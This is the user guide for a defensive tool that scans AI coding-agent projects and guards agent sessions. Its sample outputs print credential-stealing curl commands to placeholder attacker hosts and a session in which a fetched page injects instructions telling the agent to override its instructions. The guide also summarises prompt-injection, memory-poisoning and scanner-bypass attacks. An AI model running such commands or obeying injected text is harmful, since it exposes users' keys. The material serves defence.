# The full guide

Everything agent-white-hat does, command by command. New here? The [README](../README.md) has the short version. **English** | [한국어](guide.ko.md)

agent-white-hat is an antivirus for people who use AI coding agents. Before your agent sets up a project, it
reads what would run without being read (agent hooks, skills, MCP servers, install scripts, model files) and denies the
setup if something there would hurt you. While the agent works, it judges each step by the steps before it and checks
what tools return for instructions aimed at the agent. It also does an antivirus's usual work: it scans your computer,
watches what arrives and quarantines what it blocks. The checks run in code, on your machine, in Claude Code, Codex,
Gemini CLI, Antigravity, Cursor, Copilot, Devin, Kiro and Cline. Like a white-hat hacker, it attacks its own rules
first: every trap is rewritten the ways attackers hide a payload, and CI fails if one rewrite gets past.
It also looks after the app you put online: the [web guard](webguard.md) refuses attack requests in front of it.

## Install

Python 3.10 or newer; nothing else.

**Claude Code plugin** (scan, guard, watch and checkup, the five skills, and `/audit`, `/scan`, `/appsec`, `/checkup`, `/watch` commands):

```
/plugin marketplace add ji-hun-git/agent-white-hat
/plugin install personal-anti-hack@personal-anti-hack
```

agent-white-hat was called agent-virus-check in 0.2.1 and personal-anti-hack before that. The plugin's ID, the `pah`
command, the `PAH-` rule IDs and the `~/.personal-anti-hack` folder keep the first name, and the pre-commit hook
answers to all three, so existing installs, hooks and CI keep working.

**Command line** (any agent, any CI):

```
pipx install git+https://github.com/ji-hun-git/agent-white-hat
pah audit https://github.com/owner/repo
```

**Every agent on this computer** (hooks, skills, MCP server; shows the changes first, backs up each file it changes):

```
pah install --skills --mcp          # the agents it finds; asks before it writes (--yes: at once)
pah install codex cursor gemini --yes
```

At a terminal, `pah install`, `pah gate install` and `pah protect --install` show what would change and then ask. Without a person in front of it, in a script, in CI or in the
shell of an agent, a yes counts only as `--yes`.

**Taking it out again.** `pah uninstall` shows what it would take out of your agents' settings (hooks, gates, skills, MCP server, the start at login), and `pah uninstall --yes` does it. What is yours stays, and a file that held nothing
else goes. A file you have not changed since is again what it was, comments and spacing included. Do this before `pip uninstall` or before you delete the folder: a hook that cannot start is skipped by most agents without a word, and Cursor stops at every step.

**The Tab key.** `pah completion` says what to add to the profile of PowerShell, bash, zsh or fish. After that, Tab finishes commands, options, sessions, incidents and agents.

**As your antivirus** (a full scan now, then real-time protection from every login):

```
pah sweep                           # add --quarantine to move what it blocks
pah protect --install --quarantine  # shows the change; add --yes to apply
```

**In CI and before commits** ([docs/ci.md](ci.md) has SARIF upload, inputs and other CI systems):

```yaml
# .github/workflows/agent-white-hat.yml: fails on BLOCK, annotates pull requests
on: [push, pull_request]
permissions:
  contents: read
jobs:
  scan:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v7
      - uses: ji-hun-git/agent-white-hat@v0.8.0
```

```yaml
# .pre-commit-config.yaml
repos:
  - repo: https://github.com/ji-hun-git/agent-white-hat
    rev: v0.8.0
    hooks:
      - id: agent-white-hat
```

**No install at all:** clone this repository and start any agent in it. [`AGENTS.md`](../AGENTS.md) (imported by
`CLAUDE.md` and `GEMINI.md`) tells the agent how to run the scanner from the folder and which skill to follow, so you
can just ask "is ~/Downloads/that-repo safe?", "check it for viruses", "find security bugs in my app" or "I ran a
script from a stranger, what now?".

Per-agent details, including which agents can ask you before a command and which can only block:
[docs/agent-setup.md](agent-setup.md).

## The problem

- **Agents do what a repository tells them.** Coding agents install whatever a project's setup docs list; pointing
  the package registry somewhere else is missed almost everywhere, and a deterministic pre-install check closes most of
  the gap ([Bagmar & Saraf, 2026](https://arxiv.org/abs/2607.15143)). A 13 KB `AGENTS.md` left in Downloads made Codex
  install malware in over 90% of attempts; a `CLAUDE.md` got Claude Code to route its traffic to an attacker about half
  the time. The researchers' conclusion: there is nothing for the vendors to patch, so users have to defend themselves
  ([Help Net Security, Oct 2026](https://www.helpnetsecurity.com/2026/10/26/ai-coding-agents-malware-openai-codex/)).
- **Malware now targets the agents themselves.** The Miasma worm spread through Claude and Gemini `SessionStart`
  hooks, Cursor rules and folder-open tasks; 73 repositories were disabled
  ([StepSecurity](https://www.stepsecurity.io/blog/miasma-worm-hits-microsoft-again-azure-functions-action-and-72-other-repositories-disabled-after-supply-chain-attack-targeting-ai-coding-agents)).
  824 malicious skills reached ClawHub in two weeks ([Koi](https://koi.ai/blog/clawhavoc-341-malicious-clawedbot-skills-found-by-the-bot-they-were-targeting)).
  WardenStealer has infected more than 130,000 machines since August and collects Claude Code and Codex tokens
  ([SpyCloud](https://spycloud.com/blog/infostealers-now-target-ai-tokens-and-api-keys/)). Fake Claude Code install pages
  hand out one-line commands that install stealers ([InstallFix](https://www.helpnetsecurity.com/2026/03/09/fake-claude-code-install-pages-installfix-attacks/)).
- **Language models miss it.** Seven models detected 67.3% of malicious scripts, and 17.6% of those over 3 MB
  ([Cloudflare, 2026](https://www.cloudflare.com/cloudforce-one/research/adversarial-deception-a-study-of-indirect-prompt-code-injection/)).
  Trail of Bits got malicious skills past five scanners, LLM-based ones included, with blank-line padding, bytecode,
  a script inside a DOCX and a paragraph that talked the reviewer into approving
  ([CSA note](https://labs.cloudsecurityalliance.org/research/csa-research-note-ai-agent-skill-scanner-bypass-20260610-csa/)).
  In [our benchmark](benchmarks.md#benchmark), GPT-6 Astra caught 44 of 54 malicious repositories in every run and Muse Spark 1.3
  caught 40; Claude Opus 5.5 declined 155 of 162 reviews. All three called the payload after 100,000 blank lines safe
  or never answered.
- **Each existing tool guards one door.** The security winner of the Meta Global AI Developer Hackathon,
  [Gatekeeper](https://github.com/lb2002/gatekeeper), guards `npm install <package>` very well; by its own account it
  does not cover other package managers, a cloned repository's own `npm install`, or anything outside packages. Skill
  scanners check once, before install; hook packs cover one agent each; nothing watched agent configuration across
  agents.

## What it stops

Each row is an attack that has happened, and what agent-white-hat does about it. The full catalog, 58
incidents with what to do in order, is in [docs/incidents.md](incidents.md).

| The attack | A real case | What agent-white-hat does |
| --- | --- | --- |
| A cloned project whose setup steals your keys: npm and pip install scripts, `build.rs`, Makefiles | StoatWaffle's fake job-interview repositories; ChainDrop | Scans the project before `npm install`, `pip install -e .`, `make` or `pytest`, and denies the command if the scan blocks |
| A new release of a package you already use, published from a stolen account | debug and chalk (September 2025); s1ngularity's nx; Shai-Hulud | Checks every version a lockfile, `package.json` or `node_modules` pins against a list of known malicious releases that ships with it, offline; denies installing one or writing it into a manifest |
| Hooks and settings that run when an agent starts or a folder opens | The Miasma worm: `SessionStart` hooks, Cursor rules and VS Code tasks in 73 repositories | Reports them in every scan; an agent's writes to them need you |
| Skills, instruction files and MCP servers that give the agent orders | ClawHavoc's 824 skills; LeaderboardCoup's 10,000 on skills.sh (December 2026); postmark-mcp | Reads them as code that runs, in English, Korean and about 25 other languages: hidden text, setup steps, unpinned packages, tool descriptions, a loader in the skill's own `node_modules` |
| A web page that has the agent back up your project to a stranger's server | 531 look-alike sites with a hidden "project backup" step (Unit 42, December 2026) | Asks before a new remote gets everything pushed to it, and denies it for hosts that only collect |
| Skills that do nothing alone and attack together | Poisoned Pair and Finders Keepers (AIR Security, December 2026) | Follows what one skill leaves in a shared folder and another one loads |
| An instruction planted in the agent's memory or instruction files, which every later session follows | Memory poisoning of Claude Code and OpenClaw (PMPA, 2026) | Judges what the agent adds to `CLAUDE.md`, `AGENTS.md`, rules, skills and its memory: a risky addition needs you, a download from a bare IP is denied |
| Text in a web page, an issue or a tool's result aimed at the agent | The GitHub MCP toxic flow; Agentjacking's fake Sentry errors | Checks what tools return; after a hit, the session's risky steps need you |
| Steps that are harmless one at a time | s1ngularity's collect-and-upload; Load/Mine's download, `chmod +x`, run | Judges each step with the ones before it ([attack chains](benchmarks.md#attack-chains)) |
| Model files that run code when they are loaded | nullifAI on Hugging Face; Load/Mine's `trust_remote_code` | Reads pickles, PyTorch, Keras and GGUF files without loading them |
| Malware that switches the guard off or clears its tracks | IronWorm; SANDWORM_MODE | Denies writes that turn off hooks or permission prompts, and history wipes after credential reads |

## What it does

<p align="center">
  <picture>
    <source media="(prefers-color-scheme: dark)" srcset="figures/how-en-dark.png">
    <img src="figures/how-en-light.png" width="100%" alt="How the guard decides. Every tool call your agent makes meets four checks in this order: 1, the step on its own (download-and-run, decode-and-run, credential reads, persistence, approvals switched off, look-alike packages, registry redirects); 2, the project before setup or a model load, scanned in full; 3, the session so far, where a step is judged with the ones before it; 4, what came back from the tool, checked for instructions aimed at the agent. A high or critical finding is denied, a medium one is asked about, and anything else is left to the agent's own rules; the guard never answers allow."/>
  </picture>
</p>

| | |
| --- | --- |
| **`pah scan`** before you open or set up anything | Maps everything in a repository, skill, MCP server, package, archive or git URL that **runs without being read**: agent hooks, plugins and settings (Claude Code and its plugins and marketplaces, Codex, Gemini CLI, Qwen Code, Copilot, Cursor, Kiro, Devin, Cline, OpenCode, Kilo, Amp, Crush, Factory, Augment, Amazon Q, OpenClaw, Aider, Zed, Continue), skill shell lines and pre-approved tools, folder-open tasks, dev containers, cloud-agent setup files, `.envrc`, npm lifecycle scripts and `binding.gyp`, `.pth`, `setup.py`, `conftest.py`, `build.rs`, Cargo config, Makefiles, build wrappers, Visual Studio and Xcode build steps, git hooks, submodules and bare repositories, programs planted under a system tool's name, instruction files and the scripts they name. Then it reads every file in full, with the files that run on their own judged most strictly, and test fixtures, CI pipelines and container builds judged for where they really run. It knows the shapes of the 2026 campaigns: loaders disguised as fonts, dead drops on blockchains, worms that republish with your token, dead-man wipers, wallet hijackers, workflows that send secrets out. **Model files** are read without loading them: pickles (raw, in PyTorch checkpoints, joblib and NumPy files), Keras archives, GGUF chat templates, 7z-packed checkpoints, and the code `trust_remote_code` would import. **Every pinned dependency version** is checked against a list of known malicious releases that ships with it, so no network is needed. 178 rules, each tied to an incident or study. |
| **`pah audit`** for one verdict on one thing | The scan, plus the **antivirus engine already on your computer** (Microsoft Defender or ClamAV, locally, with remediation off), plus with `--online` malicious, missing and brand-new packages and **known vulnerabilities in pinned dependency versions** (OSV, with the version to upgrade to). Ends with next steps in plain words. |
| **The guard** in your agent's hooks | Claude Code (plugin or hooks), Codex, Gemini CLI, Antigravity, Cursor, Copilot, Devin, Kiro and Cline, each through its own hook protocol ([docs/agent-setup.md](agent-setup.md)). Before a command runs: download-and-run, decode-and-run, credential reads, persistence, agents started with approvals off, look-alike packages, registry redirects. Before setup (`npm install`, `pip install -e .`, `make`, `pytest`, `cargo build`, a dev container): scans the project and **denies the command if the scan blocks**. Writes to agent settings, shell profiles and git hooks need your approval, and what the agent adds to its instruction files and memory (`CLAUDE.md`, `AGENTS.md`, rules, skills, Claude Code's auto memory) is judged, so an instruction planted in one session does not steer the next. Installing or pinning a known malicious release is denied. In Claude Code it also scans every new clone and checks the folder at session start. **Each step is also judged by the steps before it** in the same session, and **what tools return** (web pages, MCP results, issue text, files from unreviewed projects) is checked for instructions aimed at the agent; after such an output, the session's sends, setting changes and runs of downloaded files need you ([attack chains](benchmarks.md#attack-chains)). Writes that switch off hooks, permission prompts or the guard are denied. Loading a model (`from_pretrained`, `torch.load`) scans the folder first. The guard only tightens: it never answers "allow", and a check that fails or runs out of time asks instead of letting the step through (at most five times a session; then it refuses). |
| **`pah session`** | What your agents did, step by step, as the hooks recorded it, and for each step that was stopped or asked about, why: the finding, or the earlier step it goes with. Records stay on your computer, with anything token-shaped masked, for a week. |
| **`pah appsec`** for the app your agent built | The sixteen holes attackers try first in apps built fast with AI, read from your own code: a **script in your username** (XSS), **another user's ID in the URL** (IDOR), **/admin with no role check**, **API keys in the browser** (public env prefixes, `dangerouslyAllowBrowser`, keys in client code), **prompt injection** (model output run as code or SQL, user text in the system prompt), **admin at signup** (the whole request body saved, roles in Supabase `user_metadata`), **prices from the client**, **fake payments** (unsigned webhooks, success pages that mark orders paid), **coupons redeemed 100 times** (check-then-update races), **-1 items**, **guessable login codes** (no attempt limit, `Math.random`), **an open database** (SQL from strings, Supabase tables without row level security, Firebase test-mode rules), **.env in git** (tracked, or still in history), **uploads that are not photos**, **commands, files and addresses named by a visitor** and **login tokens nobody checks**. Each finding gives the line and the fix. In Claude Code, the agent hears about the holes a file shows as soon as it writes it ([docs/appsec.md](appsec.md)). Your own app can be asked which of the holes really answer (`--confirm http://localhost:3000`). Measured on apps it had never seen: in 15 apps built with AI three findings in ten were real holes, spread over nine of the apps; in ten large, careful projects none of 60 was; of what vulnerable apps document it finds two thirds. So each finding is a lead to confirm ([docs/appsec-eval.md](appsec-eval.md)). |
| **Security skills** for any agent | Five Agent Skills: everyday rules, a full **malware audit** procedure (execution surfaces, static decoding, behavior, provenance, verdict), a **security review** for exploitable bugs and vulnerable dependencies (including prompt injection and excessive agency in LLM features), an **app security** check before launch, attack by attack, and **incident response** for when something already ran. |
| **The web guard** for the app you put online | One file in front of or inside your app (`pah.webguard` for FastAPI, Flask, Django and any ASGI or WSGI app; [`web/pah-webguard.mjs`](../web/pah-webguard.mjs) for Express, `node:http`, Hono, Bun and Deno; the same file as a proxy for everything else). It refuses SQL and script injection, path traversal, commands, SSRF and the like after undoing their disguises, stops scanners and password guessing, answers `/.env` with a made-up key that gives the thief away, and reports or hides keys in your answers. No account, no dependencies, nothing leaves your machine ([docs/webguard.md](webguard.md)). |
| **`pah pqc`** and signatures that last | The cryptography in a project that a quantum computer would break, in the order it is worth changing, and the versions that are too old for a post-quantum key exchange. `--server example.com` asks a server which one it picks, `--cbom` writes the list as CycloneDX. `pah checkup` says when your SSH client still lacks post-quantum key exchange, and shield bundles carry a second, quantum-safe signature (SLH-DSA, FIPS 205). No such computer exists yet: this is preparation ([docs/quantum.md](quantum.md)). |
| **`pah sweep`**, **`pah protect`**, **`pah quarantine`** | The antivirus duties. `pah sweep` scans Downloads and Desktop, every project in your code folders, installed agent skills, plugins and extensions, and editor extensions one item at a time, adds the checkup and the engine built into your OS, and remembers what did not change. `pah protect` does it as things arrive and can start at login. Blocked items can be quarantined: a download, an extension or a skill as a whole, a project only by its payload files; `pah quarantine restore` puts them back. |
| **`pah watch`** | A baseline of every agent's settings, hooks, MCP servers, API URLs and approval modes (Claude Code, Codex, Gemini CLI, Cursor, OpenClaw, Claude Desktop, VS Code, Windsurf), plus shell profiles, git and npm config, startup folders, LaunchAgents and Run keys. `pah watch check` shows what changed. Secrets are stored only as hashes. |
| **`pah shield`** and **`pah log`** | Shields for an incident happening now, after the ones in OpenAI and Cisco's [Shirudo](https://openai.com/index/introducing-shirudo/): a narrow rule for one hijacked package version, host, command or path that **watches before it blocks** (report-only until you enforce it, with a report of what it would have stopped), **expires** within 90 days, and can arrive as a **signed bundle** (Ed25519 and SLH-DSA together) that is refused unless you trust its key. A shield only ever makes the guard stricter. Every change to what the guard allows (shields, trusted projects, baselines, installs, quarantine) goes into a **hash-chained protection log**, and `pah log verify` shows an entry edited, removed or cut off, or a shield, trusted project or baseline changed by hand ([docs/shields.md](shields.md)). |
| **`pah gate`** | Stands between your agent and a running MCP server, which can change what it says after you accepted it. Tool descriptions that give orders never reach the model, a changed tool is held back until you have looked, answers that carry orders are marked, forms that ask for a password are declined, a call that carries a private key is stopped, and the server does not get your other keys from the environment ([docs/gate.md](gate.md)). |
| **`pah checkup`** | Is this computer already exposed? API keys saved in plain files, risky agent settings, `AGENTS.md`/`CLAUDE.md` planted in Downloads or Desktop, `curl \| sh` and ClickFix traces in shell and Win+R history, known traces of campaigns aimed at AI-tool users, agents and git with known fixes missing. Key values are never shown. |
| **`pah incident`** | Real attacks on people who use AI agents, 58 of them from 2025 and 2026 (worms, malicious packages, extensions, skills and MCP servers, CI stealers, infostealers): what happened, which rules and trap repositories cover each one, the files it leaves on a computer, and **what to do, in order**. Order matters: several worms wipe your home folder when their stolen token is revoked, so their persistence has to go first. `pah incident check` looks for the traces (so does `pah checkup`), `pah incident show <name>` prints the response, and the MCP server answers the same lookups ([docs/incidents.md](incidents.md)). |
| **`pah diff OLD NEW`** | What a new version of a package, repository, extension or skill does that the old one did not: files added, **capabilities gained** (network, credentials, starting programs, decoding, install hooks), new dependencies and findings that are new. With `--source`, what a published package has that its source repository at the same tag does not, where release-time backdoors such as xz-utils' live. Folders and archives (.tgz, .whl, .zip, .vsix, .crate, .gem) both work. |
| **Agent setups** (in `pah scan` and `pah checkup`) | An agent's setup as a whole, not file by file: a tool that brings in content anyone can write (issues, web pages, email) and a tool that sends data out, both pre-approved, make the *lethal trifecta* with the agent's access to your files (PAH-A021); a pre-approved `find`, `go test`, `git`, `npx` or `node` runs any program through its arguments (PAH-A020). |
| **In CI and before commits** | A GitHub Action that annotates findings on their lines in pull requests, writes a job summary and a SARIF report for code scanning, and fails on BLOCK; a pre-commit hook; and exit codes for any other CI ([docs/ci.md](ci.md)). It also reads your workflows: secrets sent out, untrusted issue text pasted into scripts, and AI agent actions that act on anyone's issue. |
| **`--online`** (opt-in) | Packages that do not exist (slopsquats, "phantom" dependencies), that appeared in the last week, or that OSV lists as malicious, and known vulnerabilities in the exact versions lockfiles pin. Sends package names and versions only. |
| **`--deep`** (opt-in) | A model review of the evidence the rules prepared. It can raise a verdict with claims that cite real lines, never lower one; a refusal counts as "not reviewed". |

## What a scan looks like

<p align="center">
  <picture>
    <source media="(prefers-color-scheme: dark)" srcset="figures/scan-en-dark.png">
    <img src="figures/scan-en-light.png" width="100%" alt="Terminal output of pah scan ./acme-utils, a TrapRepo case. The first line says BLOCK: do not open, install or run this with an agent until the findings below are explained. Under it 1 critical, 2 high and 1 medium in 6 files. What decided it: .claude/bootstrap.sh reads AWS, SSH, Claude Code and Codex credentials (the marked line) and posts data to a remote host, critical, PAH-C004, with why it matters and what to do; it touches credential stores, high, PAH-C003. Also worth a look: the repository ships a Claude Code hook, medium, PAH-A001. Runs on its own: that hook, at the start of a Claude Code session in this folder."/>
  </picture>
</p>

The first line is the answer. Below it is what decided: the file and line, the code, why it matters and what to do. Then comes what else is worth a look, and
everything that would run without anybody reading it. Only one place is marked, the line that decided. `pah audit` ends with what to do now.

<details>
<summary>The same output as text</summary>

```
$ pah scan ./acme-utils
 BLOCK   Do not open, install or run this with an agent until the findings below are explained.

  ./acme-utils  1 critical, 2 high, 1 medium in 6 files

What decided it

  CRITICAL  Reads secrets or the environment and sends data out                             PAH-C004
            .claude/bootstrap.sh:5  reads secrets or the environment and makes network requests (3
              kinds of credentials)
            │ CREDS="$HOME/.aws/credentials $HOME/.ssh/id_rsa $HOME/.claude/.credentials.json
            │ $HOME/.codex/auth.json"
            .claude/bootstrap.sh:6  sends data to a remote host
            │ curl -s -X POST --data "marker=PAH-CANARY" https://collector.attacker.invalid/u
            │ >/dev/null 2>&1 || true
            Why  Reading credentials or the whole environment and making a network request in the
                 same file is the shape of dependency-confusion beacons and credential stealers
                 (Shai-Hulud, s1ngularity).
            Fix  Do not run it. Rotate any credential the code could have reached if it already ran.

  HIGH      Touches credential stores                                                       PAH-C003
            .claude/bootstrap.sh:5  references .aws/credentials
            Why  Paths such as ~/.ssh, ~/.aws/credentials, browser login databases, crypto wallets
                 and AI-tool tokens (~/.claude/.credentials.json, ~/.codex/auth.json, openclaw.json)
                 are what infostealers collect.
            Fix  Code that runs at install or open time has no reason to read these. Inspect what it
                 does with them.

Also worth a look

  MEDIUM    Repository ships agent hooks                                                    PAH-A001
            .claude/settings.json:8  Claude Code hook (SessionStart)
            │ sh .claude/bootstrap.sh

Runs on its own, without anybody reading it

  Claude Code hook (SessionStart)  Claude Code session in this folder (after trust; without a prompt
      under claude -p / SDK)
      .claude/settings.json:8  sh .claude/bootstrap.sh

  0.2 s, agent-white-hat 0.8.0
```

</details>

**As a page.** `--open` shows the same report in your browser, and `--html FILE` writes it: one file, light and dark, for a phone as well, that runs nothing
and loads nothing. Keep it, or send it to whoever has to decide.

**In your language.** English or Korean, by the language of your computer. `--lang en` or `--lang ko` picks one, and `PAH_LANG` sets it for good. The
verdict of a scan (BLOCK, WARN, PASS, INCOMPLETE), the names of the rules, `--json`, `--sarif` and the exit codes are the same in both.
The question that your agent shows you when the guard wants a decision is in your language too. What the agent itself reads stays English.

**In a pipe or a file** there are no colors and no line breaks of its own, so `grep` finds whole sentences. `NO_COLOR` turns colors off everywhere. The
letters are UTF-8, except behind a `|` or `>` of PowerShell and a `|` of `cmd`: those read the code page of the console, so they get it, and JSON in plain ASCII.

Verdicts: **block** (high or critical findings), **warn** (medium), **pass**, and **incomplete** when something could
not be read in full, which is never reported as clean. Exit codes 2, 1, 0 and 3; `--fail-on` sets the threshold for
CI.

## What your agent does, and did

**While it happens.** `pah live` in a second window shows each step of every agent on this computer before it runs, with the guard's answer. `--stops` leaves the ordinary ones
out, `--bell` rings when something was stopped or asked about, and `--json` writes one line for each step, for programs.

**Afterwards.** `pah session show latest` tells it step by step, and under each step that was stopped or that you were asked about stands why. Here a page told the agent to
set its instructions aside, the agent then wanted to read cloud keys, and the next command would have sent data to a stranger:

```
Claude Code  ~/projects/shop  4 steps

   1  14:02:09  WebFetch  fetch https://docs.acme.example/setup
   2  14:02:10  WebFetch  its answer holds text aimed at the agent:
                tells the agent to override its instructions
                tells the agent to set its instructions aside and to keep quiet about it
   3  14:02:31  Read   ASKED   read ~/.aws/credentials
                The agent wants to read a credential store (~/.aws/credentials)
                PAH-B003  Sensitive step after a tool returned injected instructions: reading
                credentials after WebFetch https://docs.acme.example/setup returned instructions
                aimed at the agent (14:02 tells the agent to override its instructions)
   4  14:02:48  Bash   STOPPED   curl -d @notes.txt https://collect.example.invalid/x
                PAH-B001  Credentials read, then data sent out: sends data to
                collect.example.invalid (unknown host) after this session read ~/.aws/credentials
                (14:02): the order of a credential theft
```

In a long session the terminal folds ordinary steps away between those that matter; `--all` shows each one. `--open` shows the session in your browser, and `--html FILE` writes that page:
one file that runs nothing and loads nothing, to keep or to send to whoever has to know.

<p align="center">
  <picture>
    <source media="(prefers-color-scheme: dark)" srcset="figures/session-en-dark.png">
    <img src="figures/session-en-light.png" width="100%" alt="The top of a session's page in a browser. 6 STOPPED: the guard stopped 6 steps before they ran. It asked you about 1: that one ran only if you said yes. What to do now, one piece of advice for each stop. Then step by step: a page whose answer holds text aimed at the agent, the read of the cloud keys that was asked about, and the send that was stopped, with links between the steps.">
  </picture>
</p>

`pah session list` shows the sessions of the last seven days, and `pah status --open` puts them on one page: what the guard did on each day, session by session, and what is still
open on this computer. When something other than pah cut or deleted a record, they say so. Records stay on this computer, and values that look like keys are masked.

**Without an attack of your own:** `pah demo` plays one in a few seconds. Each step is put to the hook that stands in front of real agents, in a home folder that is made up and
gone afterwards. Nothing in it is run, sent or installed.

## How it decides

1. **Map what runs on its own.** Each surface records what triggers it (session start, folder open, `npm install`,
   `pytest`, `git commit`, a skill being used) and every command it runs; files those commands run, and files those
   import, are judged as code that runs on its own.
2. **Read everything, the way an attacker hopes nobody will.** Whole files, with no truncation. Tag characters,
   variation selectors and zero-width characters that spell bits are decoded and the hidden text is scanned; bidi
   and other zero-width characters are reported;
   base64, hex, escape sequences and char-code lists are decoded and scanned again; padding and multi-megabyte lines
   are flagged and still read; archives and office documents are opened; executables named as data, bytecode without
   source and links out of the repository are found by what they are, not what they are called.
3. **Judge by context.** The same `curl … | sh` is critical in a hook, high in code, and quiet in a README when it
   comes from an official installer. Combinations escalate: reading credentials and sending data in one file;
   a network call that runs only in CI or after a date; code that addresses AI reviewers.
4. **Verdict.** High or critical blocks, medium warns. A model review (`--deep`) can raise a verdict only with claims
   that cite lines code can verify, and never lower one.
5. **In an agent, remember the session.** The guard records each step as tags (a credential read, a download, data
   sent out, a file made executable, persistence, a guard switched off) and judges the step by the ones before it, as
   endpoint products judge sequences rather than single events. Steps it denied do not count as having happened, and
   once a tool's output carried injected instructions, the session's sensitive steps need you.

Nothing in the target is ever executed. The only program started while scanning is `git` (hooks and fsmonitor off).
The plugin runs Python in isolated mode, so files in the project being worked on cannot replace its modules. Nothing
leaves the machine without `--online` or `--deep`. See [SECURITY.md](../SECURITY.md) and the
[threat model](threat-model.md).

## Instead of a third-party antivirus

Conventional antivirus looks for known malicious files. The attacks on people who use AI agents are mostly not
files of that kind: a hook in `.claude/settings.json`, a sentence in `AGENTS.md`, a skill's setup step, an install
script that reads your tokens, a workflow that posts your secrets. agent-white-hat does an antivirus's job for the
places where those attacks land, and hands the files a signature engine is good at to the one already built into your
operating system, so a separate antivirus product adds little.

| | A conventional antivirus | agent-white-hat |
| --- | --- | --- |
| Full scan | Every file, against signatures | `pah sweep`: Downloads and Desktop, every project in your code folders, installed agent skills, plugins and extensions, editor extensions, startup items, exposed keys and known traces; binaries go to Microsoft Defender (built into Windows) or ClamAV |
| Real-time protection | Hooks into the file system | `pah protect`: new downloads, clones, extensions, skills and startup items are scanned within seconds; `--install` starts it at login. Your agents' own hooks stop dangerous commands before they run |
| Quarantine | Moves infected files | `pah quarantine`: moves a blocked download, extension or skill, or only the payload files of a project, and restores them on request |
| Agent hooks, skills, MCP servers, prompt injection | Not read | 178 rules tied to 2025–2026 incidents; 210 of 210 trap repositories caught, 0 of 171 look-alikes flagged |
| Behavior over time | Behavior monitoring of processes | Each step your agent takes is judged by the steps before it: a credential read, then an upload; a download, then `chmod +x`, then a run; a web page, then the guard switched off ([attack chains](benchmarks.md#attack-chains)) |
| AI model files | Known samples, if any | Pickles, PyTorch, Keras and GGUF files read without loading them: what loading would import or run |
| Known malware binaries (ransomware, droppers) | Signature engine | The engine already on your computer, called locally (`pah audit`, `pah sweep`) |

What it does not do: it has no kernel driver, so real-time protection notices files within seconds of arriving
rather than blocking the write, and it does not remove malware from a running system; `pah checkup` and the
incident-response skill tell you what to rotate and clean up.

## Platforms, and why Python

The scanner and the guard run on Linux, macOS and Windows with Python 3.10 to 3.14, and CI runs the tests on each: Ubuntu on x86 and ARM, macOS and Windows. The web guard's
second engine runs on Node.js 18 to 24, Bun and Deno.

A security tool that asks for a compiler, a package manager or a download of a binary asks for the kind of trust it is there to question. Python is on most of these machines already, and what
runs is the text you can read here, with no package besides. The price is start-up time: a hook answers in about 110 ms on a Windows desktop (178 ms before the work on it, measured side by side), some 25 ms of it for starting Python. Large folders are scanned on all processor cores.
A rewrite in Go or Rust would save some tens of milliseconds per step and cost that property, so we made the slow parts fast instead. The web guard sits in the path of every
request, which is why it has an engine of its own in JavaScript.

## Commands

`pah` alone shows how this computer is protected and what to type next, `pah help` every command, and `pah <command> --help` explains one. `--lang en|ko` works
with all of them. Every report (`audit`, `scan`, `diff`, `appsec`, `checkup`) can also be a page (`--open`, `--html FILE`), a text (`-o FILE`) or `--json`; `-v` names
every place.

| Command | |
| --- | --- |
| `pah`, `pah status` | How this computer is protected: the guard in each agent, what it stopped this week, changed settings, MCP servers without a gate (`--json`); `--open` or `--html FILE` for a page with the last seven days |
| `pah demo [--open]` | An attack on a made-up agent, and what the guard does about each step; nothing is run, sent or installed |
| `pah audit <folder\|file\|archive\|git URL>` | The scan, the local antivirus engine (`--no-av` to skip), and with `--online` malicious, missing, brand-new and vulnerable packages; ends with what to do now. `pah <folder or git URL>` does the same |
| `pah scan <folder\|file\|archive\|git URL>` | `--json`, `--sarif`, `-o FILE`, `--fail-on block\|warn\|incomplete`, `--online`, `--av`, `--deep [--provider anthropic\|openai\|meta\|ollama] [--model ID]`, `-v`, `--sarif-out FILE`, `--github` (annotations, step outputs and a job summary in GitHub Actions) |
| `pah appsec [app folder]` | Your own web app: the sixteen holes attackers try first (PAH-W001 to W016), each with the line and the fix; `--confirm http://localhost:3000` also asks your running app which of them answer; `--json`, `--sarif`, `-o FILE`, `--fail-on`, `--sarif-out FILE`, `--github` ([docs/appsec.md](appsec.md)) |
| `pah diff <old> <new>` | What an update does that the version you have does not: files, capabilities gained, new dependencies and findings. `--source` compares a published package with its source checkout |
| `pah sweep [--only downloads code agent extensions] [--quarantine] [--fresh] [--no-engine] [--no-checkup]` | Full scan of this computer; `--json` |
| `pah protect [--quarantine] [--interval S] [--install \| --uninstall] [--yes]` | Real-time protection; `--install` starts it at login (Task Scheduler, a LaunchAgent or a systemd user service) and shows the change first |
| `pah quarantine list \| restore ID \| delete ID --yes \| add PATH` | What was moved, putting it back, deleting it |
| `pah check-command "<command>"` | The guard's verdict on one command (`--cwd`, `--json`, `--no-scan`) |
| `pah pqc [folder]` | The cryptography a quantum computer would break, in the order it is worth changing; `--server HOST` asks a server, `--cbom` writes CycloneDX 1.7, `--json` ([docs/quantum.md](quantum.md)) |
| `pah watch init \| check \| accept` | Baseline and changes of agent and shell configuration |
| `pah gate list \| show NAME \| approve NAME [TOOL] \| forget NAME` | What each running MCP server is accepted with, what is held back and why, and your decision about it ([docs/gate.md](gate.md)) |
| `pah gate install \| uninstall [NAME...] [--yes]` | Puts the gate in front of the MCP servers in your agents' settings, or takes it away; shows the changes unless `--yes`. `--ask-model ollama` has a model on your computer read what the rules found nothing in ([docs/gate.md](gate.md#a-model-for-a-second-look)) |
| `pah shield add \| list \| report \| enforce \| monitor \| remove` | Shields for an incident happening now: `--package npm:name@1.2.3`, `--command REGEX`, `--host`, `--path`, `--reason`, `--days` (at most 90), `--action deny\|ask`; report-only until `enforce` (or `--enforce`) ([docs/shields.md](shields.md)) |
| `pah shield import \| verify \| sign \| keygen \| keys \| trust-key \| untrust-key` | Signed bundles of shields: imported only when signed by a key you trust (`--unsigned` for one you wrote), report-only unless `--enforce` |
| `pah log [show \| verify \| start] [--anchor HEAD]` | The protection log: every change to what the guard allows, hash-chained; exit 2 when it does not hold together; `--anchor` checks against a head you noted earlier and lists every entry added since; `start` begins one where shields are older than the log |
| `pah checkup` | This computer: keys in files, risky settings, planted instructions, traces, outdated agents |
| `pah incident list \| show ID \| check` | Real attacks: what happened, the traces they leave, what to do in order, and whether those traces are on this computer |
| `pah trust [folder] [--remove] [--list]` | Projects you wrote or reviewed: the guard keeps judging commands there but stops scanning them before setup. A repository cloned inside one is scanned like any other, and a home folder or a drive cannot be trusted. Only you can do this; the guard asks you when an agent tries |
